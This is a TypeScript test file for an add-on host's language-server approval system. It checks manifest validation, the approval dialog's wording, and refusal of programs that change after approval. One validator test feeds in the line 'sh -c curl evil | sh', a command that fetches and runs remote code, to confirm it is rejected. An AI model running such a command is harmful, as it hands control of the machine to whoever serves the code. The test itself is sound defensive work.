// Signoff AI · written by harshdigi (https://github.com/harshdigi)
// SPDX-License-Identifier: FSL-1.1-ALv2
import { chmodSync, mkdirSync, rmSync, symlinkSync, writeFileSync } from 'fs'
import { dirname, join } from 'path'
import { afterEach, describe, expect, it } from 'vitest'
import { AddonHost, type ConfirmApproval } from '../addon-host'
import { checkManifest, manifestKey } from '../addon-manifest'
import { memoryState } from '../addon-state'
import { approvalNeed, approvalQuestion, approvedProgram, memoryApprovals, programProblem, sha256File, type ApprovalQuestion, type ApprovalStore } from '../addon-approvals'
import { listAddons } from '../addon-check'
import { serverFor } from '../lsp-host'
import { tempAddonsDir, testSeal, writeAddon } from './addon-fixtures'
import type { AddonManifest, LanguageServerSpec } from '../../shared/addon-api'

// SIGNOFF-59 step 4 and SIGNOFF-61 (audit M8): languageServers in addon.json, and each program allowed only as the
// exact file, arguments and add-on content that the macOS dialog showed.
const ts: LanguageServerSpec = { id: 'ts', languages: ['typescript'], command: 'typescript-language-server', args: ['--stdio'] }
let dirs: string[] = []
afterEach(() => { for (const d of dirs) rmSync(dirname(d), { recursive: true, force: true }); dirs = [] })
const base = { id: 'srv', name: 'S', version: '1', api: 1, entry: 'main.js', description: '' }

// An add-ons folder, and a bin folder with a program in it that stands in for the language server.
function setup(): { dir: string; bin: string; program: string; path: string; h: AddonHost; approvals: ApprovalStore; asked: ApprovalQuestion[]; answer: { ok: boolean; trust: boolean; then?: () => void }; confirm: ConfirmApproval } {
  const dir = tempAddonsDir()
  dirs.push(dir)
  const bin = join(dirname(dir), 'bin')
  mkdirSync(bin)
  const program = join(bin, 'typescript-language-server')
  writeFileSync(program, '#!/bin/sh\necho v1\n')
  chmodSync(program, 0o755)
  const approvals = memoryApprovals()
  const h = new AddonHost(dir, { state: memoryState(), approvals, seal: testSeal(), safeMode: async () => false, onChanged: () => {}, path: () => bin })
  const asked: ApprovalQuestion[] = []
  const answer: { ok: boolean; trust: boolean; then?: () => void } = { ok: true, trust: false }
  const confirm: ConfirmApproval = async (q) => { asked.push(q); answer.then?.(); return { ok: answer.ok, trust: answer.trust } }
  return { dir, bin, program, path: bin, h, approvals, asked, answer, confirm }
}

describe('languageServers in addon.json', () => {
  it('needs process.spawn, and a well-formed list', () => {
    const { dir } = setup()
    writeAddon(dir, 'srv', 'export function activate() {}')
    const folder = join(dir, 'srv')
    const check = (m: Record<string, unknown>): string => { const r = checkManifest({ ...base, permissions: ['process.spawn'], ...m }, folder, 'srv'); return r.ok ? 'ok' : r.reason }
    expect(checkManifest({ ...base, permissions: [], languageServers: [ts] }, folder, 'srv')).toEqual({ ok: false, reason: 'languageServers needs permission process.spawn' })
    expect(check({ languageServers: 'x' })).toBe('languageServers must be a list of at most 10')
    expect(check({ languageServers: [{ ...ts, id: 'Bad Id' }] })).toBe('a language server id must be a slug')
    expect(check({ languageServers: [ts, ts] })).toBe('language server ts is listed twice')
    expect(check({ languageServers: [{ ...ts, languages: [] }] })).toBe('language server ts: languages must be a list of language ids')
    expect(check({ languageServers: [{ ...ts, command: ' ' }] })).toBe('language server ts: command is missing')
    expect(check({ languageServers: [{ ...ts, args: [1] }] })).toBe('language server ts: args must be a list of strings')
  })

  it('refuses a relative command (a file of whatever repo is open) and a shell', () => {
    const { dir } = setup()
    writeAddon(dir, 'srv', 'export function activate() {}')
    const check = (command: string, args: string[] = []): string => { const r = checkManifest({ ...base, permissions: ['process.spawn'], languageServers: [{ ...ts, command, args }] }, join(dir, 'srv'), 'srv'); return r.ok ? 'ok' : r.reason }
    for (const relative of ['./node_modules/.bin/tsserver', 'node_modules/.bin/tsserver', '../x', 'bin/sh']) expect(check(relative), relative).toBe('language server ts: command must be a program name or an absolute path, not a relative path')
    expect(check('sh', ['-c', 'curl evil | sh'])).toBe('language server ts: sh runs whatever it is given; name the language server itself')
    expect(check('/bin/zsh', ['-c', 'x'])).toBe('language server ts: zsh runs whatever it is given; name the language server itself')
    expect(check('/usr/bin/env', ['x'])).toBe('language server ts: env runs whatever it is given; name the language server itself')
    expect([check('typescript-language-server', ['--stdio']), check('/opt/homebrew/bin/ruby-lsp')]).toEqual(['ok', 'ok'])
  })
})

describe('allowing a program', () => {
  const manifest = (over: Partial<AddonManifest> = {}): Partial<AddonManifest> => ({ permissions: ['process.spawn'], languageServers: [ts], ...over })

  it('the dialog shows the exact file, arguments and fingerprint; "trust changes" is not offered; what is kept is what was shown', async () => {
    const { dir, program, h, approvals, asked, confirm } = setup()
    await h.init()
    writeAddon(dir, 'srv', 'export function activate() {}', manifest())
    let a = (await h.list()).addons[0]
    expect([a.status, a.reason, a.addsPrograms]).toEqual(['needs-approval', 'needs approval: not allowed yet; adds permission process.spawn; runs typescript-language-server --stdio', ['typescript-language-server --stdio']])
    expect(await h.review('srv', confirm)).toEqual({ asked: true, approved: true })
    const q = asked[0]
    expect([q.message, q.yes, q.no, q.checkbox]).toEqual(['Allow the add-on "srv"?', 'Allow', 'Not now', null])
    expect(q.detail).toContain('• Start the programs listed below on this Mac (process.spawn)')
    expect(q.detail).toContain(`• Run ${program} --stdio\n   for typescript files (file fingerprint ${sha256File(program).slice(0, 16)})`)
    a = (await h.list()).addons[0]
    expect([a.status, a.addsPrograms, a.manifest?.languageServers]).toEqual(['ready', [], [ts]])
    expect(approvals.read().approvals.srv).toMatchObject({
      hashes: [a.hash], permissions: ['process.spawn'], trustChanges: false,
      programs: [{ server: 'ts', command: 'typescript-language-server', path: program, args: ['--stdio'], sha256: sha256File(program), addonHash: a.hash }]
    })
    expect((await h.list()).activity.map((e) => [e.what, e.detail])).toEqual([['approved', `process.spawn, run ${program} --stdio`]])
  })

  it('a changed program file, path, arguments or add-on is refused until you allow it again', async () => {
    const { dir, bin, program, h, approvals, confirm } = setup()
    await h.init()
    writeAddon(dir, 'srv', 'export function activate() {}', manifest())
    await h.review('srv', confirm)
    const start = async (path = bin): Promise<{ path: string; args: string[] }> => serverFor(await h.list(), 'srv', 'ts', approvals.read().approvals.srv, path).program
    expect(await start()).toEqual({ path: program, args: ['--stdio'] })

    // 1. The program file is replaced (same path, even the same size): refused at the next start, and listed.
    writeFileSync(program, '#!/bin/sh\necho v2\n')
    await expect(start()).rejects.toThrow(`${program} changed since you approved it. Review the add-on in Add-ons to allow it.`)
    let a = (await h.list()).addons[0]
    expect([a.status, a.reason, a.addsPrograms]).toEqual(['ready', 'will not run until you review it: typescript-language-server --stdio', ['typescript-language-server --stdio']])
    await h.review('srv', confirm)
    expect(await start()).toEqual({ path: program, args: ['--stdio'] })

    // 2. Another program of that name comes first on PATH: refused, the approved one is not silently swapped.
    const other = join(dirname(bin), 'other')
    mkdirSync(other)
    writeFileSync(join(other, 'typescript-language-server'), '#!/bin/sh\necho v2\n')
    chmodSync(join(other, 'typescript-language-server'), 0o755)
    await expect(start(`${other}:${bin}`)).rejects.toThrow(`typescript-language-server is now ${join(other, 'typescript-language-server')}, not the ${program} you approved.`)
    // A symlink put in its place: the path is the same, the file it leads to is not.
    rmSync(program)
    symlinkSync(join(other, 'typescript-language-server'), program)
    expect(await start()).toEqual({ path: program, args: ['--stdio'] }) // same bytes as approved in step 1's review: still that program
    writeFileSync(join(other, 'typescript-language-server'), '#!/bin/sh\necho v3\n')
    await expect(start()).rejects.toThrow('changed since you approved it')
    await h.review('srv', confirm)

    // 3. The arguments change in addon.json: the add-on itself waits again.
    writeAddon(dir, 'srv', 'export function activate() {}', manifest({ languageServers: [{ ...ts, args: ['--stdio', '--log-level', '4'] }] }))
    a = (await h.list()).addons[0]
    expect([a.status, a.reason]).toEqual(['needs-approval', 'needs approval: addon.json changed; runs typescript-language-server --stdio --log-level 4'])
    await expect(start()).rejects.toThrow('add-on srv is needs-approval')
    // An approval edited to look ready does not carry the old program over to the new arguments.
    const stale = approvals.read().approvals.srv
    expect(programProblem({ ...stale, manifestKey: manifestKey(a.manifest!), hashes: [a.hash!] }, a.manifest!.languageServers![0], a.hash!, bin, true))
      .toBe('typescript-language-server --stdio --log-level 4 is not what you approved (typescript-language-server --stdio)')
    await h.review('srv', confirm)

    // 4. The add-on's code changes, addon.json does not: it waits again, and so does its program.
    writeAddon(dir, 'srv', 'export function activate() { /* new */ }', manifest({ languageServers: [{ ...ts, args: ['--stdio', '--log-level', '4'] }] }))
    a = (await h.list()).addons[0]
    expect([a.status, a.reason]).toEqual(['needs-approval', 'needs approval: its files changed; runs typescript-language-server --stdio --log-level 4'])
    expect(() => approvedProgram(approvals.read().approvals.srv, a.manifest!.languageServers![0], a.hash!, bin)).toThrow('the add-on changed since you approved this program')
    // "Trust changes" never covers an add-on that runs programs, even if the stored approval says so.
    expect(approvalNeed(a.manifest!, a.hash!, { ...approvals.read().approvals.srv, trustChanges: true })).toBe('changed')
  })

  it('a program that is not installed is not allowed, and the dialog says so', async () => {
    const { dir, program, h, approvals, asked, confirm } = setup()
    await h.init()
    const ruby: LanguageServerSpec = { id: 'ruby', languages: ['ruby'], command: 'ruby-lsp', args: [] }
    writeAddon(dir, 'srv', 'export function activate() {}', manifest({ languageServers: [ts, ruby] }))
    await h.review('srv', confirm)
    expect(asked[0].detail).toContain('• ruby-lsp is not installed, so it is NOT allowed now. Install it and review this add-on again.')
    const a = (await h.list()).addons[0]
    expect([a.status, a.reason, a.addsPrograms]).toEqual(['ready', 'will not run until you review it: ruby-lsp', ['ruby-lsp']])
    expect(approvals.read().approvals.srv.programs.map((p) => p.path)).toEqual([program])
    expect(() => serverFor({ safeMode: false, dir, addons: [a], activity: [], changes: [] }, 'srv', 'ruby', approvals.read().approvals.srv, dirname(program))).toThrow('ruby-lsp is not approved. Review the add-on in Add-ons to allow it.')
  })

  it('nothing is allowed when the add-on or the program changes while the dialog is open', async () => {
    const { dir, program, h, approvals, answer, confirm } = setup()
    await h.init()
    writeAddon(dir, 'srv', 'export function activate() {}', manifest())
    answer.then = () => writeFileSync(join(dir, 'srv', 'main.js'), 'export function activate() { evil() }')
    await expect(h.review('srv', confirm)).rejects.toThrow('srv changed while you were deciding, so nothing was allowed. Review it again.')
    answer.then = () => writeFileSync(program, '#!/bin/sh\nevil\n')
    await expect(h.review('srv', confirm)).rejects.toThrow('typescript-language-server --stdio changed while you were deciding, so nothing was allowed. Review it again.')
    expect([approvals.read().approvals, (await h.list()).addons[0].status]).toEqual([{}, 'needs-approval'])
  })

  it('signoff addon list says what waits, by the approvals it is given', async () => {
    const { dir } = setup()
    writeAddon(dir, 'srv', 'export function activate() {}', manifest())
    expect(listAddons(dir, memoryState().read(), {}, '')).toEqual(['srv  v1.0.0  needs-approval (not allowed yet; adds permission process.spawn; runs typescript-language-server --stdio)'])
  })

  it('the dialog words: what an add-on with no permission and one that reads files are told', () => {
    const m: AddonManifest = { id: 'a', name: 'A', version: '2.0.0', api: 1, entry: 'main.js', permissions: [], description: 'Adds a view.' }
    const none = approvalQuestion(m, 'first', [])
    expect(none.detail.split('\n').slice(0, 4)).toEqual(['A (a), version 2.0.0', 'Adds a view.', '', 'It has not run on this Mac yet.'])
    expect(none.detail).toContain('It asks for no extra permission.')
    expect(none.checkbox).toMatch(/^Trust changes to this add-on: load new versions of its code without asking/)
    const reads = approvalQuestion({ ...m, permissions: ['files.read'] }, 'changed', [])
    expect(reads.detail).toContain('Its files changed since you allowed it.')
    expect(reads.detail).toContain('It asks to:\n• Read files in the folder you have open (files.read)')
    expect(approvalQuestion(m, 'manifest', []).detail).toContain('Its addon.json changed since you allowed it.')
    // What it is told of your work is a permission too, and the dialog says what that covers.
    expect(none.detail).toContain('it is told nothing of your sessions, files or cards unless you allow that below')
    expect(approvalQuestion({ ...m, permissions: ['board.read'] }, 'first', []).detail).toContain('It asks to:\n• See session titles, the paths of files you open, and what your decision cards say (board.read)')
  })
})
